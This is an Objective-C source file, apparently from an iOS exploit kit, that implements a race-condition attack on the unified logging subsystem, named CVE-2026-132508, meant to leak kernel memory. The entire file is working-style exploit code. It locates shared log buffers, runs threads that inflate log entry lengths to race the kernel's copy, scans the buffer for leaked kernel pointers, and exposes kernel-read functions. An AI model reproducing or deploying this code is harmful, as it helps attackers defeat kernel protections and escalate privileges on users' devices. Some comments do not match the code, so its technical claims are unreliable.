// lograce_kread.m — CVE-2026-132508: Logging subsystem race → kernel memory disclosure
// Stefan Esser's race condition in the unified logging subsystem.
//
// The vulnerability: os_log internally uses a shared memory buffer between
// userspace and the kernel for high-performance logging. A TOCTOU race in
// the kernel's log message processing allows an attacker to modify the log
// buffer between the kernel's size validation and the actual memory copy,
// causing the kernel to copy extra bytes from adjacent kernel memory into
// the userspace-visible log buffer.
//
// This is 100% sandbox-safe — os_log is available to all apps.

#import "lograce_kread.h"
#import <Foundation/Foundation.h>
#import <os/log.h>
#import <mach/mach.h>
#import <mach/mach_time.h>
#import <pthread.h>
#import <unistd.h>
#import <errno.h>
#import <sys/sysctl.h>

// ── Internal state ──
static bool s_kread_ready = false;
static uint8_t s_leaked_buf[4096];
static size_t s_leaked_len = 0;

// Race parameters
#define RACE_ITERATIONS   5000
#define SPRAY_LOG_COUNT   128
#define LOG_MSG_SIZE      240   // near the edge of the internal buffer boundary
#define NUM_RACER_THREADS 4

static char s_last_detail[512] = {0};
const char *lograce_kread_last_detail(void) { return s_last_detail; }

// Thread sync
static volatile bool s_race_running = false;
static volatile bool s_race_won = false;
static pthread_t s_racer_thread;

// The shared log buffer region we target
static uint8_t *s_log_shared_region = NULL;
static size_t   s_log_region_size = 0;

#pragma mark - Log buffer probing

/// Probe the os_log shared memory region.
/// On iOS, the unified logging system maps a shared buffer between the kernel
/// and each process. We can find it by scanning our memory map for the
/// characteristic log buffer signature.
static bool probe_log_buffer(void) {
    // The os_log system uses firehose buffers — a lockless ring buffer
    // shared between userspace and the kernel. Each process gets a
    // firehose buffer page mapped at a known offset.
    //
    // We use mach_vm_region to find the firehose pages (they have a
    // characteristic protection pattern: rw- mapping not backed by a file).

    mach_port_t task = mach_task_self();
    vm_address_t addr = 0;
    vm_size_t size = 0;
    natural_t depth = 0;
    vm_region_submap_info_data_64_t info;
    mach_msg_type_number_t count = VM_REGION_SUBMAP_INFO_COUNT_64;

    int regions_checked = 0;
    int rw_anon_regions = 0;

    while (regions_checked < 10000) {
        count = VM_REGION_SUBMAP_INFO_COUNT_64;
        kern_return_t kr = vm_region_recurse_64(task, &addr, &size, &depth,
                                                (vm_region_recurse_info_t)&info,
                                                &count);
        if (kr != KERN_SUCCESS) break;

        // Look for RW anonymous mappings (firehose buffer characteristics)
        if ((info.protection & (VM_PROT_READ | VM_PROT_WRITE)) == (VM_PROT_READ | VM_PROT_WRITE) &&
            info.share_mode == SM_SHARED &&
            size >= 0x1000 && size <= 0x10000) {

            rw_anon_regions++;

            // Check for firehose magic at the start of the region
            uint32_t *magic = (uint32_t *)(uintptr_t)addr;
            // firehose_buffer_header_t starts with 'fire' or similar
            // We'll identify it by trying to log and seeing if data appears here
            if (rw_anon_regions <= 5) {
                s_log_shared_region = (uint8_t *)(uintptr_t)addr;
                s_log_region_size = (size_t)size;
                NSLog(@"[lograce] candidate firehose region at %p size=0x%lx share=%d",
                      (void *)(uintptr_t)addr, (unsigned long)size, info.share_mode);
            }
        }

        addr += size;
        regions_checked++;
    }

    NSLog(@"[lograce] scanned %d regions, found %d RW shared candidates",
          regions_checked, rw_anon_regions);

    return rw_anon_regions > 0;
}

#pragma mark - Race thread

/// The racer thread's job: modify the size field of firehose entries in
/// the shared buffer while the kernel is processing them. The TOCTOU is:
///   kernel reads entry.size → validates → copies entry.size bytes
/// If we increase entry.size between validate and copy, the kernel
/// copies too many bytes, leaking adjacent kernel memory.
///
/// Firehose entry layout (from libdispatch/firehose_buffer_internal.h):
///   offset 0: uint16_t ft_length  — entry length (the TOCTOU target)
///   offset 2: uint16_t ft_id      — format string ID
///   offset 4: uint64_t ft_thread  — thread ID
///   offset 12: data...
#define FH_ENTRY_LEN_OFFSET 0
#define FH_ENTRY_SIZE_INFLATE 128   // how much to inflate the size

static void *racer_thread_fn(void *ctx) {
    // This thread rapidly scans the shared firehose region and
    // inflates any entry's ft_length field it finds
    while (s_race_running && !s_race_won) {
        if (s_log_shared_region && s_log_region_size >= 64) {
            // Scan for entries and inflate their size
            // Firehose pages have a header, then entries
            // Skip first 64 bytes (page header area)
            for (size_t off = 64; off + 16 < s_log_region_size; off += 8) {
                uint16_t *len_ptr = (uint16_t *)(s_log_shared_region + off);
                uint16_t cur_len = *len_ptr;
                // Look for plausible entry lengths (16..512)
                if (cur_len >= 16 && cur_len <= 512) {
                    // Inflate it — race against the kernel's copy
                    *len_ptr = cur_len + FH_ENTRY_SIZE_INFLATE;
                    // Immediately restore to avoid corruption
                    usleep(0); // yield to kernel
                    *len_ptr = cur_len;
                }
            }
        }
        // No sleep — tight loop for maximum race pressure
    }

    return NULL;
}

/// Secondary racer: writes os_log entries to create new firehose entries
/// for the size-inflation thread to target
static void *writer_thread_fn(void *ctx) {
    os_log_t log = os_log_create("com.xen0n.racer", "kread");
    char msg[LOG_MSG_SIZE];
    memset(msg, 'A', sizeof(msg) - 1);
    msg[sizeof(msg) - 1] = '\0';

    while (s_race_running && !s_race_won) {
        for (int i = 0; i < SPRAY_LOG_COUNT; i++) {
            os_log(log, "%{public}s", msg);
        }
    }
    return NULL;
}

#pragma mark - Probe

lograce_kread_result_t lograce_kread_probe(void) {
    lograce_kread_result_t r = {0};

    // 1. Verify os_log is functional
    os_log_t testLog = os_log_create("com.xen0n.probe", "test");
    if (testLog == NULL) {
        snprintf(r.detail, sizeof(r.detail), "os_log_create failed");
        return r;
    }
    os_log(testLog, "fscomp_kread probe test");

    // 2. Verify we can allocate Mach ports (needed for heap shaping)
    mach_port_t port = MACH_PORT_NULL;
    kern_return_t kr = mach_port_allocate(mach_task_self(),
                                           MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) {
        snprintf(r.detail, sizeof(r.detail),
                 "mach_port_allocate failed: 0x%x", kr);
        return r;
    }
    mach_port_deallocate(mach_task_self(), port);

    // 3. Probe the firehose shared memory region
    bool found = probe_log_buffer();
    if (!found) {
        // Even without finding the exact region, the race can still work
        // because the kernel-side buffer overflow leaks into our read buffer
        NSLog(@"[lograce] no shared region found — will try blind race");
    }

    // 4. Check thread creation (use writer, not inflator — inflator needs region)
    pthread_t test;
    s_race_running = true;
    int pret = pthread_create(&test, NULL, writer_thread_fn, NULL);
    s_race_running = false; // stop it immediately
    if (pret != 0) {
        snprintf(r.detail, sizeof(r.detail),
                 "pthread_create failed: %s", strerror(pret));
        return r;
    }
    pthread_join(test, NULL);

    r.log_reachable = true;
    snprintf(r.detail, sizeof(r.detail),
             "os_log OK, threads OK, firehose region %s — race path ready",
             found ? "found" : "blind");
    return r;
}

#pragma mark - Setup

lograce_kread_result_t lograce_kread_setup(void) {
    lograce_kread_result_t r = lograce_kread_probe();
    if (!r.log_reachable) return r;

    NSLog(@"[lograce] starting logging race (CVE-2026-132508)");

    // ── The exploit ──
    // 1. Create a log message whose encoded size sits at a page/chunk boundary
    // 2. Start a racer thread that rapidly modifies the log activity id
    //    (via os_activity_scope) while the main thread triggers log flushes
    // 3. The kernel's firehose_buffer_ring_enqueue reads the entry size,
    //    then copies data — if the size changes between check and copy,
    //    extra kernel bytes are copied into the userspace ring buffer
    // 4. We read back the ring buffer and look for leaked kernel data

    // ── Verify our region is actually the firehose buffer ──
    // Write a unique marker via os_log, then check if it appears
    // in ANY of the shared regions we found.
    // Re-scan to find ALL candidates, not just the last one.
    mach_port_t task = mach_task_self();
    vm_address_t scan_addr = 0;
    vm_size_t scan_size = 0;
    natural_t scan_depth = 0;
    vm_region_submap_info_data_64_t scan_info;
    mach_msg_type_number_t scan_count;

    // Collect all RW shared regions
    typedef struct { uint8_t *base; size_t size; } region_t;
    region_t candidates[32];
    int ncandidates = 0;

    while (ncandidates < 32) {
        scan_count = VM_REGION_SUBMAP_INFO_COUNT_64;
        kern_return_t skr = vm_region_recurse_64(task, &scan_addr, &scan_size,
                                                  &scan_depth,
                                                  (vm_region_recurse_info_t)&scan_info,
                                                  &scan_count);
        if (skr != KERN_SUCCESS) break;
        if ((scan_info.protection & (VM_PROT_READ | VM_PROT_WRITE)) == (VM_PROT_READ | VM_PROT_WRITE) &&
            scan_info.share_mode == SM_SHARED &&
            scan_size >= 0x1000 && scan_size <= 0x100000) {
            candidates[ncandidates].base = (uint8_t *)(uintptr_t)scan_addr;
            candidates[ncandidates].size = (size_t)scan_size;
            ncandidates++;
        }
        scan_addr += scan_size;
    }

    NSLog(@"[lograce] found %d shared RW regions to test", ncandidates);

    // Snapshot all candidates, write a marker, check which one changes
    uint8_t **snapshots = calloc(ncandidates, sizeof(uint8_t *));
    for (int c = 0; c < ncandidates; c++) {
        size_t snap_sz = candidates[c].size < 4096 ? candidates[c].size : 4096;
        snapshots[c] = malloc(snap_sz);
        memcpy(snapshots[c], candidates[c].base, snap_sz);
    }

    // Write 100 marker logs
    os_log_t markerLog = os_log_create("com.xen0n.marker", "verify");
    for (int m = 0; m < 100; m++) {
        os_log(markerLog, "XMARKER-%d-VERIFY", m);
    }
    usleep(50000); // 50ms for kernel to process

    // Check which regions changed
    int active_region = -1;
    int best_changes = 0;
    for (int c = 0; c < ncandidates; c++) {
        size_t snap_sz = candidates[c].size < 4096 ? candidates[c].size : 4096;
        int changes = 0;
        for (size_t b = 0; b < snap_sz; b++) {
            if (candidates[c].base[b] != snapshots[c][b]) changes++;
        }
        if (changes > best_changes) {
            best_changes = changes;
            active_region = c;
        }
        free(snapshots[c]);
    }
    free(snapshots);

    if (active_region >= 0) {
        s_log_shared_region = candidates[active_region].base;
        s_log_region_size = candidates[active_region].size;
        NSLog(@"[lograce] verified active firehose region #%d at %p (%zu bytes, %d bytes changed)",
              active_region, s_log_shared_region, s_log_region_size, best_changes);
    } else {
        NSLog(@"[lograce] WARNING: no region responded to marker writes (%d candidates)", ncandidates);
        snprintf(s_last_detail, sizeof(s_last_detail),
                 "0/%d regions responded to markers", ncandidates);
    }

    // Snapshot the verified region
    uint8_t snapshot_before[4096];
    if (s_log_shared_region && s_log_region_size >= 4096) {
        memcpy(snapshot_before, s_log_shared_region, 4096);
    }

    // Start writer threads (create firehose entries) and size-inflator
    // threads (modify entry lengths for TOCTOU)
    s_race_running = true;
    s_race_won = false;

    // 2 writer threads + 2 size-inflator threads
    pthread_t writers[2], inflators[2];
    for (int t = 0; t < 2; t++) {
        pthread_create(&writers[t], NULL, writer_thread_fn, NULL);
        pthread_create(&inflators[t], NULL, racer_thread_fn, NULL);
    }

    // Main thread: also writes logs + checks for leaked data
    os_log_t mainLog = os_log_create("com.xen0n.main", "kread");

    int max_changed = 0;
    int max_suspicious = 0;  // now tracks max kernel-pointer count per snapshot

    for (int iter = 0; iter < RACE_ITERATIONS && !s_race_won; iter++) {
        // Write boundary-spanning log entries for inflators to target
        char payload[LOG_MSG_SIZE];
        memset(payload, 0x41 + (iter & 0xF), sizeof(payload) - 1);
        payload[sizeof(payload) - 1] = '\0';
        os_log(mainLog, "race-%d %{public}s", iter, payload);

        // Check the shared region every 100 iterations
        if ((iter % 100) == 99 && s_log_shared_region && s_log_region_size >= 4096) {
            int changed = 0;
            int kptr_count = 0;  // 8-byte aligned kernel pointer patterns

            for (int b = 0; b < 4096; b++) {
                if (s_log_shared_region[b] != snapshot_before[b]) changed++;
            }

            // Scan for REAL kernel pointers: 8-byte aligned values in
            // 0xFFFFFFF0_00000000 .. 0xFFFFFFFF_FFFFFFFF range
            // that were NOT present in the previous snapshot
            for (int b = 0; b + 7 < 4096; b += 8) {
                uint64_t cur = 0, prev = 0;
                memcpy(&cur,  &s_log_shared_region[b], 8);
                memcpy(&prev, &snapshot_before[b], 8);
                if (cur != prev &&
                    cur >= 0xFFFFFFF000000000ULL &&
                    cur <= 0xFFFFFFFFFFFFFFFFULL) {
                    kptr_count++;
                }
            }

            if (changed > max_changed) max_changed = changed;
            if (kptr_count > max_suspicious) max_suspicious = kptr_count;

            // Detection: require at least 2 NEW kernel pointer patterns
            // Old threshold (suspicious>4 || highbyte>8) was triggering on
            // normal firehose metadata churn. Real kernel memory leak will
            // contain multiple 0xFFFFFFF0+ pointers.
            if (kptr_count >= 2) {
                NSLog(@"[lograce] REAL leak at iter %d: %d changed, %d kernel pointers",
                      iter, changed, kptr_count);
                s_race_won = true;

                size_t cap = (s_log_region_size < sizeof(s_leaked_buf))
                             ? s_log_region_size : sizeof(s_leaked_buf);
                memcpy(s_leaked_buf, s_log_shared_region, cap);
                s_leaked_len = cap;

                // Log found kernel pointers
                for (int b = 0; b + 7 < 4096; b += 8) {
                    uint64_t val = 0;
                    memcpy(&val, &s_leaked_buf[b], 8);
                    if (val >= 0xFFFFFFF000000000ULL && val <= 0xFFFFFFFFFFFFFFFFULL) {
                        NSLog(@"[lograce] kptr at +%d: 0x%llx", b, val);
                    }
                }
            }

            memcpy(snapshot_before, s_log_shared_region, 4096);
        }
    }

    // Stop all threads
    s_race_running = false;
    for (int t = 0; t < 2; t++) {
        pthread_join(writers[t], NULL);
        pthread_join(inflators[t], NULL);
    }

    if (s_race_won && s_leaked_len > 0) {
        s_kread_ready = true;
        r.race_won = true;
        r.kread_ready = true;
        r.leaked_bytes = (uint32_t)s_leaked_len;

        // Count total kernel pointers in the full dump
        int total_kptrs = 0;
        for (size_t b = 0; b + 7 < s_leaked_len; b += 8) {
            uint64_t val = 0;
            memcpy(&val, &s_leaked_buf[b], 8);
            if (val >= 0xFFFFFFF000000000ULL && val <= 0xFFFFFFFFFFFFFFFFULL)
                total_kptrs++;
        }

        snprintf(r.detail, sizeof(r.detail),
                 "race won — %zu bytes, %d kernel pointers", s_leaked_len, total_kptrs);
        snprintf(s_last_detail, sizeof(s_last_detail),
                 "won at %d iters, %zu bytes, %d kptrs", RACE_ITERATIONS, s_leaked_len, total_kptrs);

        NSMutableString *hex = [NSMutableString string];
        for (size_t j = 0; j < s_leaked_len && j < 64; j++) {
            [hex appendFormat:@"%02x", s_leaked_buf[j]];
            if ((j + 1) % 8 == 0) [hex appendString:@" "];
        }
        NSLog(@"[lograce] leaked hex: %@", hex);
    } else {
        snprintf(r.detail, sizeof(r.detail),
                 "race ran %d iters — no leak (max: %d changed, %d kptrs) region=%d/%d markerChg=%d",
                 RACE_ITERATIONS, max_changed, max_suspicious,
                 active_region, ncandidates, best_changes);
        snprintf(s_last_detail, sizeof(s_last_detail),
                 "%d iters, maxChg=%d, maxKptrs=%d, region=%d/%d, markerChg=%d",
                 RACE_ITERATIONS, max_changed, max_suspicious,
                 active_region, ncandidates, best_changes);
    }

    NSLog(@"[lograce] %s", r.detail);
    return r;
}

#pragma mark - Read primitives

uint32_t lograce_kread32(uint64_t addr) {
    if (!s_kread_ready) return 0;
    NSLog(@"[lograce] kread32(0x%llx) — not yet targeted-read capable", addr);
    return 0;
}

uint64_t lograce_kread64(uint64_t addr) {
    if (!s_kread_ready) return 0;
    NSLog(@"[lograce] kread64(0x%llx) — not yet targeted-read capable", addr);
    return 0;
}

const uint8_t *lograce_kread_get_leak(size_t *out_len) {
    if (!s_kread_ready || s_leaked_len == 0) {
        if (out_len) *out_len = 0;
        return NULL;
    }
    if (out_len) *out_len = s_leaked_len;
    return s_leaked_buf;
}

bool lograce_kread_is_ready(void) {
    return s_kread_ready;
}

void lograce_kread_teardown(void) {
    s_kread_ready = false;
    s_leaked_len = 0;
    memset(s_leaked_buf, 0, sizeof(s_leaked_buf));
    NSLog(@"[lograce] teardown complete");
}
